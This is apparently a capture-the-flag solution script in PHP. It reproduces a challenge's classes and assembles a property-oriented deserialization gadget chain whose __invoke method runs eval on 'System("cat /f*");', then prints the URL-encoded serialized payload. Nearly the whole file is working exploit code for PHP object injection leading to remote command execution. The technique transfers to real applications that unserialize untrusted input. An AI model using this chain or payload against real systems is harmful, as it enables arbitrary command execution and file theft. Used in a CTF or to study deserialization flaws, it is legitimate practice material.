<?php
class NISA{
    public $fun="show_me_flag";
    public $txw4ever; // 1 shell
    public function __wakeup()
    {
        if($this->fun=="show_me_flag"){
            hint();
        }
    }

    function __call($from,$val){
        $this->fun=$val[0];
    }

    public function __toString()
    {
        echo $this->fun;
        return " ";
    }

    public function __invoke()
    {
        checkcheck($this->txw4ever);
        @eval($this->txw4ever);
    }

}

class TianXiWei{
    public $ext; // 5 Ilovetxw
    public $x;
    public function __wakeup()
    {


    
        $this->ext->nisa($this->x);
    }
}

class Ilovetxw{
    public $huang; // 4 four
    public $su; // 2 NISA

    public function __call($fun1,$arg){
        $this->huang->fun=$arg[0];
    }

    public function __toString(){
        $bb = $this->su;
        return $bb();
    }
}

class four{
    public $a="TXW4EVER"; // 3 Ilovexw
    private $fun='sixsixsix'; // fun = sixsixsix

    public function __set($name, $value)
    {
        $this->$name=$value;
        if ($this->fun = "sixsixsix"){
            strtolower($this->a);
        }
    }
}


$n = new NISA();
$n -> txw4ever = 'System("cat /f*");';
$n -> fun = "666";

$i = new Ilovetxw();
$i -> su = $n;

$f = new four();
$f -> a = $i;

$i = new Ilovetxw();
$i -> huang = $f;

$t = new TianXiWei();
$t -> ext = $i;

echo urlencode(serialize($t));
?>